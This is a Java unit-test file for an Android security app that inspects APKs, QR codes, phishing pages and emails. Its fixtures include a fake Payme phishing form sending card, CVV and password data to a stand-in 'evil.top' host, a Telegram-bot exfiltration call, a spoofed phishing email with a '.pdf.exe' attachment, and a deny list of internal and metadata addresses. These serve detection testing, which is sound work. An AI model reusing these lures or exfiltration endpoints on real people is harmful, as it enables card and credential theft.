/*
 * This file is part of SecGram for Android.
 * It is licensed under GNU GPL v. 2 or later.
 */
package org.telegram.secgram;

import static org.junit.Assert.*;

import com.google.zxing.BarcodeFormat;
import com.google.zxing.common.BitMatrix;
import com.google.zxing.qrcode.QRCodeWriter;

import org.junit.Test;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collections;
import java.util.List;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

// APK, QR codes, phishing pages and letters.
public class FileTest {

    private static final String TOKEN = "123456789:" + "AAabcdefghijklmnopqrstuvwxyz_012345";

    private static boolean has(Finding.Report report, Finding.Severity severity, String text) {
        for (Finding finding : report.findings) {
            if (finding.severity == severity && finding.text.contains(text)) {
                return true;
            }
        }
        return false;
    }

    private static String all(Finding.Report report) {
        final StringBuilder b = new StringBuilder();
        for (Finding finding : report.findings) {
            b.append(finding.severity).append(' ').append(finding.text).append('\n');
        }
        return b.toString();
    }

    // ------------------------------------------------------------------ APK

    static byte[] dex(String... strings) {
        final ByteArrayOutputStream data = new ByteArrayOutputStream();
        final int[] offsets = new int[strings.length];
        for (int i = 0; i < strings.length; ++i) {
            offsets[i] = 0x70 + 4 * strings.length + data.size();
            int length = strings[i].length();
            while (length > 127) {
                data.write(length & 127 | 128);
                length >>= 7;
            }
            data.write(length);
            final byte[] bytes = strings[i].getBytes(StandardCharsets.UTF_8);
            data.write(bytes, 0, bytes.length);
            data.write(0);
        }
        final ByteBuffer b = ByteBuffer.allocate(0x70 + 4 * strings.length + data.size()).order(ByteOrder.LITTLE_ENDIAN);
        b.put("dex\n035\0".getBytes());
        b.putInt(0x38, strings.length).putInt(0x3C, 0x70);
        for (int i = 0; i < offsets.length; ++i) {
            b.putInt(0x70 + 4 * i, offsets[i]);
        }
        b.position(0x70 + 4 * strings.length);
        b.put(data.toByteArray());
        return b.array();
    }

    private static File apk(String... strings) throws Exception {
        final File file = File.createTempFile("secgram", ".apk");
        file.deleteOnExit();
        try (ZipOutputStream zip = new ZipOutputStream(new FileOutputStream(file))) {
            zip.putNextEntry(new ZipEntry("classes.dex"));
            zip.write(dex(strings));
            zip.putNextEntry(new ZipEntry("lib/arm64-v8a/libx.so"));
            zip.putNextEntry(new ZipEntry("assets/index.js"));
            zip.write("var a='https://panel.evil.top/gate.php';".getBytes());
        }
        return file;
    }

    @Test
    public void addressesAndTokensOfApps() throws Exception {
        final char[] longText = new char[300];
        Arrays.fill(longText, 'я');
        final ApkInspector.Info info = ApkInspector.inspect(apk("https://api.telegram.org/bot", new String(longText) + " http://185.10.20.30:8080/a.", TOKEN,
            "http://schemas.android.com/apk/res/android", "android.provider.Telephony.SMS_RECEIVED", "performGlobalAction", "12:30"), "a.apk");
        assertEquals(new java.util.TreeSet<>(Arrays.asList("https://api.telegram.org/bot", "http://185.10.20.30:8080/a", "https://panel.evil.top/gate.php")), info.urls);
        assertEquals(Collections.singleton(TOKEN), info.botTokens);
        assertEquals(Collections.singleton("libx.so"), info.libraries);
        final Finding.Report report = ApkInspector.findings(info);
        assertTrue(all(report), has(report, Finding.Severity.CRITICAL, "токен") && has(report, Finding.Severity.CRITICAL, "банковского трояна") && has(report, Finding.Severity.WARNING, "IP-адресу"));
        assertFalse(ApkInspector.describe(info), ApkInspector.describe(info).contains("http://185"));

        final Finding.Report clean = ApkInspector.findings(ApkInspector.inspect(apk("hello", "https://mycompany.uz/api"), "b.apk"));
        assertTrue(all(clean), clean.findings.isEmpty());
    }

    @Test
    public void brokenDexIsSafe() {
        final byte[] good = dex("one", "two");
        for (int i = 0; i < good.length; ++i) {
            ApkInspector.dexStrings(Arrays.copyOf(good, i), value -> { });
            final byte[] bad = good.clone();
            bad[i] = -1;
            ApkInspector.dexStrings(bad, value -> { });
        }
    }

    @Test
    public void comparesApps() throws Exception {
        final ApkInspector.Info a = ApkInspector.inspect(apk("https://bank.uz/api"), "bank.apk");
        final ApkInspector.Info b = ApkInspector.inspect(apk("https://bank.uz/api", "https://evil.top/x", TOKEN), "bank-mod.apk");
        a.packageName = b.packageName = "uz.bank";
        a.signer = "aa";
        b.signer = "bb";
        final String text = ApkInspector.compare(a, b);
        assertTrue(text, text.contains("РАЗНЫЕ ПОДПИСИ") && text.contains("+ hxxps[://]evil[.]top/x") && text.contains("+ " + TOKEN) && !text.contains("bank[.]uz/api"));
        b.signer = "aa";
        assertTrue(ApkInspector.compare(a, b).contains("одним ключом"));
        assertTrue(ApkInspector.compare(a, a).contains("совпадают"));
    }

    @Test
    public void yaraLooksInsideArchives() throws Exception {
        final List<Yara.Match> found = new ArrayList<>();
        final StringBuilder padding = new StringBuilder();
        for (int i = 0; i < 200; ++i) {
            padding.append("padding ");
        }
        YaraRules.scanArchive(Yara.compile(YaraRules.EXAMPLE), apk(padding.toString(), "https://api.telegram.org/bot", TOKEN), System.currentTimeMillis() + 10000, found);
        assertEquals(1, found.size());
        assertTrue(YaraRules.describe(found.get(0)), YaraRules.describe(found.get(0)).contains("Telegram_Bot_Stealer — Отправляет данные Telegram-боту, в classes.dex"));
    }

    // ------------------------------------------------------------------- QR

    private static int[] picture(boolean inverted, String... contents) throws Exception {
        final int size = 300;
        final int[] pixels = new int[size * contents.length * size];
        for (int i = 0; i < contents.length; ++i) {
            final BitMatrix m = new QRCodeWriter().encode(contents[i], BarcodeFormat.QR_CODE, size, size);
            for (int y = 0; y < size; ++y) {
                for (int x = 0; x < size; ++x) {
                    pixels[y * size * contents.length + i * size + x] = m.get(x, y) != inverted ? 0xFF000000 : 0xFFFFFFFF;
                }
            }
        }
        return pixels;
    }

    @Test
    public void readsQrCodes() throws Exception {
        assertEquals(Collections.singletonList("https://evil.top/a"), QrCheck.decode(picture(false, "https://evil.top/a"), 300, 300));
        assertEquals(Collections.singletonList("WIFI:S:x;;"), QrCheck.decode(picture(true, "WIFI:S:x;;"), 300, 300));
        assertEquals(2, QrCheck.decode(picture(false, "first code", "second code"), 600, 300).size());
        assertTrue(QrCheck.decode(new int[90000], 300, 300).isEmpty());
        assertTrue(QrCheck.decode(new int[1], 1, 1).isEmpty());
    }

    @Test
    public void explainsQrCodes() {
        assertTrue(has(QrCheck.analyze("tg://login?token=abc"), Finding.Severity.CRITICAL, "ВХОДА"));
        assertTrue(has(QrCheck.analyze("sgnl://linkdevice?uuid=1"), Finding.Severity.CRITICAL, "привязки"));
        assertTrue(has(QrCheck.analyze("WIFI:T:nopass;S:Free;;"), Finding.Severity.NOTICE, "БЕЗ пароля"));
        assertTrue(QrCheck.analyze("https://payme-uz.top/login").atLeast(Finding.Severity.HIGH));
        assertFalse(QrCheck.analyze("https://payme.uz/pay").atLeast(Finding.Severity.WARNING));
        assertTrue(QrCheck.analyze("просто текст 123").findings.isEmpty());
    }

    // ----------------------------------------------------------------- Page

    @Test
    public void findsPhishingForms() {
        final SafePage.Page page = SafePage.analyze("http://payme-bonus.top/", "<html><head><title>Payme &mdash; бонус</title><style>p{}</style></head><body><!-- <form action='https://hidden.uz'> -->"
            + "<h1>Получите 500&nbsp;000 сум</h1><script>var x='<p>нет</p>'; fetch('https://api.telegram.org/bot1/sendMessage')</script><img src='//cdn.other.ru/a.png'>"
            + "<form action=\"https://collect.evil.top/save.php\"><input type=hidden name=id value=1><input name='card' placeholder='Номер карты'><input name=\"cvv\"><input type=password name=p>"
            + "<button>Получить</button></form></body></html>");
        assertEquals("Payme — бонус", page.title);
        assertEquals("Получите 500 000 сум\nПолучить", page.text);
        assertEquals(1, page.forms.size());
        assertTrue(page.forms.get(0), page.forms.get(0).startsWith("→ hxxps[://]collect[.]evil[.]top/save.php\n   Номер карты [номер карты], cvv [CVV], p [пароль]"));
        assertTrue(all(page.report), has(page.report, Finding.Severity.HIGH, "Страница просит: CVV, номер карты, пароль") && has(page.report, Finding.Severity.CRITICAL, "«payme»")
            && has(page.report, Finding.Severity.HIGH, "другой сайт: evil[.]top") && has(page.report, Finding.Severity.CRITICAL, "Telegram-боту") && has(page.report, Finding.Severity.INFO, "other[.]ru")
            && has(page.report, Finding.Severity.HIGH, "без шифрования"));
    }

    @Test
    public void ordinaryPagesAreCalm() {
        final SafePage.Page page = SafePage.analyze("https://payme.uz/login", "<title>Payme</title><p>Вход в личный кабинет Payme, лучший сервис оплаты</p><form action='/in'><input type=password name=p></form>");
        assertFalse(all(page.report), page.report.atLeast(Finding.Severity.HIGH));
        assertTrue(SafePage.analyze("https://a.uz/", "<p>Новости о Google и Telegram сегодня, читать далее</p>").report.findings.isEmpty());
        final SafePage.Page svg = SafePage.analyze("https://a.uz/", "<!DOCTYPE html><title>Первый\nзаголовок</title><svg><title>Иконка</title></svg><p>Текст</p>");
        assertEquals("Первый заголовок", svg.title);
        assertEquals("Текст", svg.text);
        assertEquals("<script>", SafePage.unescape("&lt;script&#62;"));
        assertEquals("Привет", SafePage.decode(new byte[] { (byte) 0xCF, (byte) 0xF0, (byte) 0xE8, (byte) 0xE2, (byte) 0xE5, (byte) 0xF2 }, "text/html; charset=windows-1251"));
    }

    @Test(timeout = 60000)
    public void hostilePagesDoNotHang() {
        for (String piece : new String[] { "<!--", "<a ", "<script", "<script>", "<div x=\"", "<div x='a' ", "<", "&", "<title>", "<form>", "</script" }) {
            final StringBuilder b = new StringBuilder();
            while (b.length() < 1_000_000) {
                b.append(piece);
            }
            final long started = System.currentTimeMillis();
            SafePage.analyze("https://a.uz/", b.toString());
            MailAnalyzer.analyze(("From: a@b.uz\nContent-Type: text/html\n\n" + b).getBytes());
            assertTrue(piece + ": " + (System.currentTimeMillis() - started) + " ms", System.currentTimeMillis() - started < 5000);
        }
    }

    @Test
    public void neverAsksInternalServers() throws Exception {
        for (String url : new String[] { "http://127.0.0.1/", "http://192.168.1.1/admin", "https://10.0.0.5/", "http://169.254.169.254/latest", "http://[::1]/", "http://0.0.0.0/", "file:///etc/passwd", "ftp://a.uz/" }) {
            try {
                SafePage.checkAddress(url);
                fail(url);
            } catch (Exception expected) {
            }
        }
        SafePage.checkAddress("http://93.184.216.34/");
    }

    // --------------------------------------------------------------- Letter

    private static final String LETTER = "Return-Path: <bounce@mailer.evil.top>\r\n"
        + "Received: from mx.evil.top (mx.evil.top [185.10.20.30])\r\n\tby mx.company.uz with ESMTPS id 1; Tue, 1 Dec 2026 10:00:02 +0500\r\n"
        + "Received: from localhost (unknown [91.92.93.94]) by mx.evil.top; Tue, 1 Dec 2026 10:00:00 +0500\r\n"
        + "Authentication-Results: mx.company.uz;\r\n spf=fail smtp.mailfrom=evil.top;\r\n dkim=none; dmarc=fail header.from=payme-help.top\r\n"
        + "From: =?utf-8?B?U3VwcG9ydCBQYXltZQ==?= \"help@payme.uz\" <info@payme-help.top>\r\nReply-To: boss@gmail.com\r\nTo: user@company.uz\r\n"
        + "Subject: =?UTF-8?Q?=D0=A1=D1=80=D0=BE=D1=87=D0=BD=D0=BE?=\r\n =?UTF-8?Q?_123?=\r\nMessage-ID: <1@x>\r\nMIME-Version: 1.0\r\n"
        + "Content-Type: multipart/mixed; boundary=\"b1\"\r\n\r\npreamble\r\n--b1\r\nContent-Type: multipart/alternative; boundary=b2\r\n\r\n"
        + "--b2\r\nContent-Type: text/plain; charset=windows-1251\r\nContent-Transfer-Encoding: quoted-printable\r\n\r\n=CF=F0=E8=E2=E5=F2, =\r\nhttps://evil.top/plain\r\n"
        + "--b2\r\nContent-Type: text/html; charset=utf-8\r\n\r\n<p>Войдите: <a href=\"https://login.evil.top/?a=1&amp;b=2\"><b>https://payme.uz/login</b></a></p>\r\n--b2--\r\n"
        + "--b1\r\nContent-Type: application/octet-stream; name=x\r\nContent-Transfer-Encoding: base64\r\nContent-Disposition: attachment; filename*=UTF-8''%D1%81%D1%87%D1%91%D1%82.pdf.exe\r\n\r\nTVqQAAMA\r\nAAAE\r\n--b1--\r\nepilogue";

    @Test
    public void readsLetters() {
        final byte[] data = LETTER.getBytes(StandardCharsets.UTF_8);
        assertTrue(MailAnalyzer.looksLikeMail("letter.txt", data));
        assertFalse(MailAnalyzer.looksLikeMail("notes.txt", "From: me\nпросто текст\n".getBytes()));
        final MailAnalyzer.Letter letter = MailAnalyzer.analyze(data);
        assertEquals(3, letter.parts.size());
        assertTrue(letter.text, letter.text.contains("Тема: Срочно 123\n") && letter.text.contains("Support Payme") && letter.text.contains("SPF: fail") && letter.text.contains("DMARC: fail")
            && letter.text.contains("1. localhost [91.92.93.94] → mx.evil.top\n2. mx.evil.top [185.10.20.30] → mx.company.uz\n") && letter.text.contains("счёт.pdf.exe (9 байт)"));
        assertTrue(letter.body, letter.body.contains("Привет, https://evil.top/plain") && letter.body.contains("https://login.evil.top/?a=1&b=2"));
        final Finding.Report r = letter.report;
        assertTrue(all(r), has(r, Finding.Severity.CRITICAL, "чужой адрес (payme.uz)") && has(r, Finding.Severity.HIGH, "Ответ уйдёт на другой домен: gmail.com")
            && has(r, Finding.Severity.HIGH, "DMARC не пройден") && has(r, Finding.Severity.HIGH, "SPF не пройден") && has(r, Finding.Severity.CRITICAL, "показывает «payme.uz»"));
        assertTrue(all(r), all(r).contains("счёт.pdf.exe: "));
    }

    @Test
    public void ordinaryLettersAreCalm() {
        final MailAnalyzer.Letter letter = MailAnalyzer.analyze(("Received: from mail.company.uz ([93.184.216.34]) by mx.other.uz; x\nAuthentication-Results: mx.other.uz; spf=pass; dkim=pass; dmarc=pass\n"
            + "From: Ali <ali@company.uz>\nTo: b@other.uz\nSubject: =?koi8-r?B?8NLJ18XU?=\n\nHello\nhttps://company.uz/a\n").getBytes());
        assertTrue(letter.text, letter.text.contains("Тема: Привет\n") && letter.text.contains("DKIM: pass ✅"));
        assertFalse(all(letter.report), letter.report.atLeast(Finding.Severity.NOTICE));
        assertTrue(letter.body.startsWith("Hello"));
        final byte[] data = LETTER.getBytes(StandardCharsets.UTF_8);
        for (int i = 0; i < data.length; i += 7) {
            MailAnalyzer.analyze(Arrays.copyOf(data, i));
        }
    }
}
